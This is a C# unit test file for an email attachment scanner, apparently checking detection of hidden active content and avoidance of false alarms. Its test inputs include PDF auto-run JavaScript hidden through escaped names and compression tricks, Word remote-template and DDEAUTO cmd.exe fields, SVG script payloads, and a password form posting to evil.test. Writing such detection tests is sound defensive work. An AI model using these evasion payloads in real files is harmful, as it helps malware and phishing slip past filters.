using System.IO.Compression;
using System.Text;
using BlueMail.Scanner;

namespace BlueMail.UnitTests.Scanner;

/// <summary>Active content written in ways programs accept and a plain text search misses (BUG-438), and clean files it took for it (BUG-437).</summary>
public class HiddenContentTests
{
    private static async Task<ScanResult> Scan(byte[] data, string name) => await new BlueMailScanner().ScanAsync(new MemoryStream(data), name);

    private static byte[] L1(string s) => Encoding.Latin1.GetBytes(s);

    private static byte[] Zlib(byte[] data)
    {
        using var ms = new MemoryStream();
        using (var z = new ZLibStream(ms, CompressionLevel.Optimal, leaveOpen: true))
        {
            z.Write(data);
        }

        return ms.ToArray();
    }

    private static byte[] Pdf(string dict, byte[] stream) => [.. L1($"%PDF-1.7\n1 0 obj\n<<{dict}>>\nstream\n"), .. stream, .. L1("\nendstream\nendobj\n%%EOF")];

    [Fact]
    public async Task Image_bytes_that_happen_to_spell_short_names_are_no_script()
    {
        // 9 of 20 clean files of 20 MB were refused for these.
        (await Scan(Pdf("/Subtype/Image/Filter/DCTDecode", [0xFF, 0xD8, .. L1("\u0091/JS\u0090\u0007/AA\u0001\u00f3")]), "scan.pdf")).Status.Should().Be(ScanStatus.Clean);
        (await Scan(Pdf("/Subtype/Image/Filter/FlateDecode", Zlib(L1("\u0091/JS\u0090\u0007/AA\u0001\u00f3"))), "scan.pdf")).Status.Should().Be(ScanStatus.Clean);
    }

    [Theory]
    [InlineData("/OpenAction 2 0 R /S /JavaScript /JS (app.alert(1))")]
    [InlineData("/AA << /O 3 0 R >> /JS 5 0 R")]
    [InlineData("/AA%x\n<< /O 3 0 R >> /J#53 %y\r <6170>")]
    public async Task Scripts_that_run_by_themselves_are_refused(string dict) => (await Scan(Pdf(dict, [1]), "a.pdf")).Status.Should().Be(ScanStatus.Malicious);

    private const string Script = "<< /OpenAction << /S /JavaScript /JS (app.alert(1)) >> >>                                                  ";

    [Fact]
    public async Task Compressed_streams_are_read_however_they_are_described()
    {
        var z = Zlib(L1(Script));
        (await Scan(Pdf("/Type/ObjStm/Filter/FlateDecode", z), "a.pdf")).Status.Should().Be(ScanStatus.Malicious);
        (await Scan(Pdf("/Filter/Fl#61teDecode", z), "a.pdf")).Status.Should().Be(ScanStatus.Malicious, "an escaped name");
        (await Scan(Pdf("/Filter/FlateDecode/X(" + new string('x', 5000) + ")", z), "a.pdf")).Status.Should().Be(ScanStatus.Malicious, "a long dictionary");
        (await Scan(Pdf("/Filter/FlateDecode", [.. z[..^4], 0, 0, 0, 0]), "a.pdf")).Status.Should().Be(ScanStatus.Malicious, "a wrong checksum");
        (await Scan(Pdf("/Filter/FlateDecode", [.. Stored(L1(Script)), 0xFF, 0xFF]), "a.pdf")).Status.Should().Be(ScanStatus.Malicious, "damaged after the script");
        (await Scan([.. L1("%PDF-1.7\n% stream\n"), .. Pdf("/Filter/FlateDecode", z)], "a.pdf")).Status.Should().Be(ScanStatus.Malicious, "the word in a comment before");
        (await Scan(Pdf("/Filter[/ASCIIHexDecode/FlateDecode]", L1(Convert.ToHexString(z) + ">")), "a.pdf")).Status.Should().Be(ScanStatus.Malicious);
        (await Scan(Pdf("/Filter[/ASCII85Decode/FlateDecode]", L1(Ascii85(z) + "~>")), "a.pdf")).Status.Should().Be(ScanStatus.Malicious);
    }

    [Fact]
    public async Task A_small_pdf_that_expands_is_read_in_little_memory()
    {
        // The script stands across the end of the first megabyte, and again no more: one place to find it.
        var big = new byte[30 * 1024 * 1024];
        big.AsSpan().Fill((byte)' ');
        L1(Script).CopyTo(big, (1024 * 1024) - 40);
        var pdf = Pdf("/Filter/FlateDecode", Zlib(big));
        big = null;
        await Scan(pdf, "warm.pdf");
        var before = GC.GetAllocatedBytesForCurrentThread();
        var r = await Scan(pdf, "a.pdf");
        var peak = GC.GetAllocatedBytesForCurrentThread() - before;
        r.Status.Should().Be(ScanStatus.Malicious);
        // All pieces together: text of two bytes a character per megabyte, never held at once.
        peak.Should().BeLessThan(160L * 1024 * 1024);
    }

    /// <summary>A stored block that is not the last; what follows it here is no block.</summary>
    private static byte[] Stored(byte[] d) => [0x78, 0x9C, 0, (byte)d.Length, (byte)(d.Length >> 8), (byte)~d.Length, (byte)(~d.Length >> 8), .. d];

    private static string Ascii85(byte[] data)
    {
        var sb = new StringBuilder();
        for (var i = 0; i < data.Length; i += 4)
        {
            var n = Math.Min(4, data.Length - i);
            uint v = 0;
            for (var j = 0; j < 4; j++)
            {
                v = (v << 8) | (j < n ? data[i + j] : (byte)0);
            }

            var digits = new char[5];
            for (var j = 4; j >= 0; j--, v /= 85)
            {
                digits[j] = (char)('!' + (v % 85));
            }

            sb.Append(digits, 0, n + 1);
        }

        return sb.ToString();
    }

    [Fact]
    public async Task Streams_inside_each_other_that_give_nothing_take_a_bounded_time()
    {
        // Every "stream" starts data of empty stored blocks that runs through all the others.
        var ms = new MemoryStream();
        ms.Write("%PDF-1.7\n"u8);
        while (ms.Length < 8 * 1024 * 1024)
        {
            // An empty stored block, then one that carries the word and the next header as its content.
            byte[] word = [.. "stream\n"u8, 0x78, 0x9C];
            ms.Write([0, (byte)word.Length, 0, (byte)~word.Length, 0xFF, .. word]);
        }

        var clock = System.Diagnostics.Stopwatch.StartNew();
        await Scan([.. ms.ToArray()], "a.pdf");
        clock.Elapsed.Should().BeLessThan(TimeSpan.FromSeconds(30));
    }

    private static byte[] Office(string part, byte[] content)
    {
        using var ms = new MemoryStream();
        using (var zip = new ZipArchive(ms, ZipArchiveMode.Create, leaveOpen: true))
        {
            foreach (var (name, data) in new[] { ("[Content_Types].xml", "<Types/>"u8.ToArray()), (part, content) })
            {
                using var s = zip.CreateEntry(name).Open();
                s.Write(data);
            }
        }

        return ms.ToArray();
    }

    private const string Template = "http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate";

    [Fact]
    public async Task A_remote_template_is_found_in_any_form_of_xml()
    {
        async Task<ScanStatus> Rels(byte[] xml) => (await Scan(Office("word/_rels/settings.xml.rels", xml), "a.docx")).Status;
        (await Rels(L1($"<Relationships><Relationship Type=\"{Template}\" Target=\"http://x.test/a\" TargetMode=\"External\"/></Relationships>"))).Should().Be(ScanStatus.Malicious);
        (await Rels(L1($"<Relationships><Relationship Type='{Template}' Target='http://x.test/a' TargetMode = 'External'/></Relationships>"))).Should().Be(ScanStatus.Malicious);
        (await Rels(L1($"<r:Relationships xmlns:r='u'><r:Relationship Type='{Template}' Target='http://x.test/a' TargetMode='&#69;xternal'/></r:Relationships>"))).Should().Be(ScanStatus.Malicious);
        var utf16 = $"<?xml version='1.0' encoding='utf-16'?><Relationships><Relationship Type='{Template}' Target='http://x.test/a' TargetMode='External'/></Relationships>";
        (await Rels([0xFE, 0xFF, .. Encoding.BigEndianUnicode.GetBytes(utf16)])).Should().Be(ScanStatus.Malicious);
        (await Rels(L1($"<Relationships><Relationship Type=\"{Template}\" Target=\"http://x.test/a\" TargetMode=\"External\"/><broken"))).Should().Be(ScanStatus.Malicious);
        (await Rels(L1("<Relationships><Relationship Type='http://x/hyperlink' Target='http://x.test' TargetMode='External'/></Relationships>"))).Should().Be(ScanStatus.Clean);
    }

    [Theory]
    [InlineData("<w:instrText> DDEAUTO c:\\\\windows\\\\cmd.exe</w:instrText>", ScanStatus.Malicious)]
    [InlineData("<w:instrText> </w:instrText></w:r><w:r><w:instrText>D</w:instrText></w:r><w:r><w:instrText>DEAU</w:instrText></w:r><w:r><w:instrText>TO x</w:instrText>", ScanStatus.Malicious)]
    [InlineData("<w:instrText> PAGE </w:instrText></w:r><w:r><w:fldChar/></w:r><w:r><w:instrText>DDE x</w:instrText>", ScanStatus.Malicious)]
    [InlineData("<w:fldSimple w:instr='DDE x y'/>", ScanStatus.Malicious)]
    [InlineData("<w:instrText> PAGE </w:instrText></w:r><w:r><w:t>DDE is an old technique</w:t>", ScanStatus.Clean)]
    public async Task Dde_fields_are_put_together(string run, ScanStatus expected) =>
        (await Scan(Office("word/document.xml", L1($"<w:document xmlns:w='u'><w:p><w:r>{run}</w:r></w:p></w:document>")), "a.docx")).Status.Should().Be(expected);

    [Fact]
    public async Task Pages_are_read_as_a_browser_reads_them()
    {
        const string svg = "<svg xmlns='http://www.w3.org/2000/svg'><script>1</script></svg>";
        (await Scan([0xFF, 0xFE, .. Encoding.Unicode.GetBytes(svg)], "a.svg")).Status.Should().Be(ScanStatus.Malicious);
        (await Scan([0xFE, 0xFF, .. Encoding.BigEndianUnicode.GetBytes(svg)], "a.svg")).Status.Should().Be(ScanStatus.Malicious);
        (await Scan(L1("<svg/onload=alert(1)>"), "a.svg")).Status.Should().Be(ScanStatus.Malicious);
        var far = "<!--" + new string('x', 5000) + "--><form action=\"http://evil.test/\"><input type=\"password\"></form>";
        (await Scan(L1(far), "a.html")).Status.Should().Be(ScanStatus.Malicious);
        (await Scan(L1("plain words"), "a.html")).Status.Should().Be(ScanStatus.Clean);
    }

    private sealed class Counting(ScanStatus answer) : IFileScanner
    {
        public int Calls { get; private set; }

        public Task<ScanResult> ScanAsync(Stream content, string? fileName, CancellationToken ct = default)
        {
            Calls++;
            return Task.FromResult(new ScanResult(answer, answer == ScanStatus.Clean ? [] : [new ScanFinding("x", answer, "")], "unknown"));
        }
    }

    [Theory]
    [InlineData(ScanStatus.Malicious, 0)]
    [InlineData(ScanStatus.Suspicious, 1)]
    public async Task Layers_after_a_refusal_do_not_unpack_the_file_again(ScanStatus first, int calls)
    {
        // BUG-439: the hash and pattern layers read every member of the bomb the first layer had stopped at.
        var next = new Counting(ScanStatus.Clean);
        (await new CompositeScanner([new Counting(first), next]).ScanAsync(new MemoryStream([1]), "a")).Status.Should().Be(first);
        next.Calls.Should().Be(calls);
    }
}
